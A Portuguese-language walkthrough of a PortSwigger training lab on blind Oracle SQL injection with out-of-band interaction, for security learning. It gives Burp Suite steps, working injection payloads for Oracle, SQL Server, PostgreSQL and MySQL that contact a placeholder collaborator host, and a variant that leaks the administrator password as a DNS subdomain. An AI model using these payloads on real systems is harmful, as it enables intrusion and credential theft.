# Lab 16 — Blind SQL injection with out-of-band interaction

**Nível:** Expert
**URL:** https://portswigger.net/web-security/sql-injection/blind/lab-out-of-band
**Categoria:** SQL Injection

## Objetivo
Explorar blind SQL injection para forçar o servidor a realizar uma consulta DNS para um servidor controlado (Burp Collaborator), provando a execução de queries assíncronas.

## Vulnerabilidade
O banco é Oracle. A query SQL é executada assincronamente — não afeta a resposta HTTP de forma alguma. Nenhuma das técnicas anteriores (conditional responses, errors, time delays) funciona. A única forma de detectar é via interações de rede out-of-band (OOB). O payload explora o processamento XML do Oracle (`EXTRACTVALUE` com `xmltype`) para forçar requisições HTTP/DNS externas. Requer Burp Suite Professional (para acesso ao Burp Collaborator).

## Passos para resolver
1. Abra o Burp Suite Professional e acesse a aba **Collaborator**.
2. Clique em "Copy to clipboard" para copiar o subdomínio do Collaborator (ex: `0efdymgw1o5w9inae8mg4dfrgim9ay.oastify.com`).
3. Intercepte a requisição contendo o cookie `TrackingId`.
4. Envie para o Repeater.
5. Substitua o valor do `TrackingId` pelo payload abaixo, inserindo o subdomínio do Collaborator.
6. No Repeater, clique com o botão direito no payload e selecione **"Insert Collaborator payload"** para inserir o subdomínio automaticamente.
7. Envie a requisição.
8. Na aba Collaborator, clique em **"Poll now"**.
9. Observe que uma interação DNS foi registrada para o seu subdomínio.
10. O lab está resolvido.

## Payload
Oracle via XXE (URL-encoded para uso no cookie):
```
TrackingId=x'+UNION+SELECT+EXTRACTVALUE(xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//SEU-COLABORADOR.oastify.com/">+%25remote%3b]>'),'/l')+FROM+dual--
```

Versão decodificada (mais legível):
```sql
x' UNION SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://SEU-COLABORADOR.oastify.com/"> %remote;]>'),'/l') FROM dual--
```

Payload alternativo (Oracle com UTL_INADDR — requer privilégios elevados):
```sql
x' UNION SELECT UTL_INADDR.get_host_address('SEU-COLABORADOR.oastify.com') FROM dual--
```

Payloads OOB por banco de dados:
```sql
-- Oracle (XXE)
UNION SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://COLABORADOR/"> %remote;]>'),'/l') FROM dual

-- Microsoft SQL Server
'; exec master..xp_dirtree '//COLABORADOR/a'--

-- PostgreSQL
'; copy (SELECT '') to program 'nslookup COLABORADOR'--

-- MySQL (apenas Windows)
LOAD_FILE('\\\\COLABORADOR\\a')
```

Payload de exfiltração de dados (variante avançada):
```sql
x' UNION SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://'||(SELECT password FROM users WHERE username='administrator')||'.COLABORADOR/"> %remote;]>'),'/l') FROM dual--
```
(a senha aparece como subdomínio na interação DNS registrada no Collaborator)

## Por que funciona
- Técnicas OOB são necessárias quando a aplicação processa queries completamente fora do ciclo de resposta HTTP.
- O Oracle `EXTRACTVALUE` com XMLType explora o processamento XML para forçar requisições HTTP/DNS externas.
- O Burp Collaborator é um servidor público controlado pela PortSwigger que registra interações DNS, HTTP e SMTP.
- Esta é classificada como nível Expert porque requer Burp Professional e entendimento avançado de XXE e processamento XML do Oracle.
- Na variante de exfiltração, a senha é embutida como subdomínio da requisição DNS, permitindo roubo de dados em um único request.
